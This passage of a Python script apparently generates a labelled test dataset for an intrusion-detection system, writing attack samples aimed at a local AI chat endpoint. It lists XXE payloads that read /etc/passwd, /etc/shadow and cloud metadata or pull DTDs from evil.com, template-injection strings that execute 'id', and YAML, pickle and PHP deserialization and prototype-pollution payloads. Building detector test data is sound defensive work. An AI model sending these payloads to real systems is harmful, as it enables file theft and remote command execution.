            "scenario_id": "SCN-SSRF", "scenario_type": "ssrf_attempt",
            "expected_detection": "ssrf_attempt", "expected_severity": "high",
            "endpoint": "http://localhost:8000/api/v1/ai/chat", "method": "POST",
            "actor_role": "attacker", "source_ip": f"10.0.{random.randint(1,255)}.{random.randint(1,254)}",
            "payload": payload, "obfuscation": obf, "ground_truth": "attack",
            "notes": f"SSRF to {payload[:50]}",
        })
    print(f"  Generated {min(SAMPLES_PER_SCENARIO, len(all_ssrf))} SSRF samples")
    
    # ── XXE (XML External Entity) ─────────────────────────
    print(f"\n[10/12] Generating {SAMPLES_PER_SCENARIO} XXE samples...")
    xxe_payloads = [
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.com/xxe">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.com/evil.dtd"> %xxe;]>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_INFO">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY % ext SYSTEM "http://evil.com/ext.dtd">%ext;%param;]>',
    ]
    all_xxe = list(set(xxe_payloads))
    if len(all_xxe) < SAMPLES_PER_SCENARIO:
        extra = []
        targets = ["file:///etc/passwd", "file:///etc/shadow", "file:///c:/windows/win.ini",
                   "http://evil.com/xxe", "php://filter/convert.base64-encode/resource=/etc/passwd",
                   "expect://id", "gopher://127.0.0.1:6379/_INFO", "file:///proc/self/environ",
                   "file:///var/www/html/config.php", "http://169.254.169.254/latest/meta-data/"]
        for t in targets:
            extra.append(f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "{t}">]><foo>&xxe;</foo>')
            extra.append(f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "{t}">]><root><data>&xxe;</data></root>')
        all_xxe = list(set(all_xxe + extra))
    for i in range(min(SAMPLES_PER_SCENARIO, len(all_xxe))):
        rows.append({
            "scenario_id": "SCN-XXE", "scenario_type": "xxe_attempt",
            "expected_detection": "xxe_attempt", "expected_severity": "critical",
            "endpoint": "http://localhost:8000/api/v1/ai/chat", "method": "POST",
            "actor_role": "attacker", "source_ip": f"10.0.{random.randint(1,255)}.{random.randint(1,254)}",
            "payload": all_xxe[i], "obfuscation": "none", "ground_truth": "attack",
            "notes": f"XXE payload",
        })
    print(f"  Generated {min(SAMPLES_PER_SCENARIO, len(all_xxe))} XXE samples")
    
    # ── Template Injection ────────────────────────────────
    print(f"\n[11/12] Generating {SAMPLES_PER_SCENARIO} Template Injection samples...")
    template_payloads = [
        "{{7*7}}", "{{config}}", "{{self}}", "{{''.__class__}}",
        "${7*7}", "${env:SECRET}", "${'cat /etc/passwd'.execute()}",
        "{{constructor.constructor('alert(1)')()}}",
        "{{''.__class__.__mro__[2].__subclasses__()}}",
        "{{request|attr('application')|attr('__self__')}}",
        "<%= 7*7 %>", "#{7*7}", "{% debug %}",
        "{{ 'a'.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null).exec('id') }}",
    ]
    all_tpl = list(set(template_payloads))
    if len(all_tpl) < SAMPLES_PER_SCENARIO:
        extra = []
        engines = ["{{", "${", "<%=", "#{", "{%"]
        victims = ["7*7", "config", "self", "''.__class__", "env", "request", "application", "user", "settings", "debug"]
        for eng in engines:
            for v in victims:
                if eng == "{{":
                    extra.append("{{" + v + "}}")
                elif eng == "${":
                    extra.append("${" + v + "}")
                elif eng == "<%=":
                    extra.append("<%= " + v + " %>")
                elif eng == "#{":
                    extra.append("#{" + v + "}")
                elif eng == "{%":
                    extra.append("{% " + v + " %}")
        all_tpl = list(set(all_tpl + extra))
    for i in range(min(SAMPLES_PER_SCENARIO, len(all_tpl))):
        rows.append({
            "scenario_id": "SCN-TPL", "scenario_type": "template_injection",
            "expected_detection": "template_injection", "expected_severity": "high",
            "endpoint": "http://localhost:8000/api/v1/ai/chat", "method": "POST",
            "actor_role": "attacker", "source_ip": f"10.0.{random.randint(1,255)}.{random.randint(1,254)}",
            "payload": all_tpl[i], "obfuscation": "none", "ground_truth": "attack",
            "notes": f"Template injection",
        })
    print(f"  Generated {min(SAMPLES_PER_SCENARIO, len(all_tpl))} template injection samples")
    
    # ── CSRF / Insecure Deserialization ───────────────────
    print(f"\n[12/12] Generating {SAMPLES_PER_SCENARIO} CSRF/Deserialization samples...")
    csrf_payloads = [
        # CSRF tokens
        '<form action="http://target.com/transfer" method="POST"><input name="amount" value="1000"></form>',
        '<img src="http://target.com/delete-account">',
        # PHP deserialization
        'O:8:"stdClass":1:{s:3:"cmd";s:2:"id";}',
        'a:2:{s:4:"user";s:5:"admin";s:4:"pass";s:8:"password";}',
        # Java deserialization
        'rO0ABXNyABdqYXZhLnV0aWwuTGlua2VkTGlzdAAAAAAA',
        # YAML deserialization
        '!!python/object/apply:os.system ["id"]',
        # Pickle
        'cos\nsystem\n(S\'id\'\ntR.',
        # JSON injection
        '{"__proto__": {"isAdmin": true}}',
        '{"constructor": {"prototype": {"isAdmin": true}}}',
    ]
    all_csrf = list(set(csrf_payloads))
    for i in range(min(SAMPLES_PER_SCENARIO, len(all_csrf))):
        obf = "csrf_form" if "<form" in all_csrf[i] else "deserialization" if "O:" in all_csrf[i] or "!!" in all_csrf[i] else "proto_pollution"
        rows.append({
            "scenario_id": "SCN-CSRF", "scenario_type": "csrf_deserialization",
            "expected_detection": "suspicious_activity", "expected_severity": "high",
            "endpoint": "http://localhost:8000/api/v1/ai/chat", "method": "POST",
            "actor_role": "attacker", "source_ip": f"10.0.{random.randint(1,255)}.{random.randint(1,254)}",
            "payload": all_csrf[i], "obfuscation": obf, "ground_truth": "attack",
            "notes": f"CSRF/Deserialization",
        })
    print(f"  Generated {min(SAMPLES_PER_SCENARIO, len(all_csrf))} CSRF/deserialization samples")
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    csv_path = OUTPUT_DIR / f"custom-ids-dataset_{timestamp}.csv"
    json_path = OUTPUT_DIR / f"custom-ids-dataset_{timestamp}.json"
    
    # CSV
    fieldnames = [
        "scenario_id", "scenario_type", "expected_detection", "expected_severity",
        "endpoint", "method", "actor_role", "source_ip", "payload",
        "obfuscation", "ground_truth", "notes"
    ]
    with open(csv_path, "w", newline="", encoding="utf-8") as f:
        writer = csv.DictWriter(f, fieldnames=fieldnames)
        writer.writeheader()
        writer.writerows(rows)
    
    # JSON
    with open(json_path, "w", encoding="utf-8") as f:
        json.dump(rows, f, indent=2, ensure_ascii=False)
    
    # ── Statistics ─────────────────────────────────────────
    total = len(rows)
    attacks = len([r for r in rows if r["ground_truth"] == "attack"])
    normals = len([r for r in rows if r["ground_truth"] == "normal"])
    
    scenario_counts = {}
    obfuscation_counts = {}
    for r in rows:
        st = r["scenario_type"]
        scenario_counts[st] = scenario_counts.get(st, 0) + 1
        if r["obfuscation"] != "none":
            obf = r["obfuscation"]
            obfuscation_counts[obf] = obfuscation_counts.get(obf, 0) + 1
    
    print("\n" + "=" * 60)
    print("DATASET GENERATION COMPLETE")
    print("=" * 60)
    print(f"Total samples:     {total}")
    print(f"  Attack samples:  {attacks}")
    print(f"  Normal samples:  {normals}")
    print(f"\nPer-scenario breakdown:")
    for st, count in sorted(scenario_counts.items()):
        print(f"  {st:<25} {count:>5}")
    print(f"\nObfuscation techniques used:")
    for obf, count in sorted(obfuscation_counts.items(), key=lambda x: -x[1]):
        print(f"  {obf:<25} {count:>5}")
    print(f"\nOutput files:")
    print(f"  CSV:  {csv_path}")
    print(f"  JSON: {json_path}")
    
    # ── Checksum ───────────────────────────────────────────
    with open(csv_path, "rb") as f:
        sha256 = hashlib.sha256(f.read()).hexdigest()
    print(f"\nSHA-256: {sha256}")
    
    return csv_path, json_path, rows


if __name__ == "__main__":
    generate_dataset()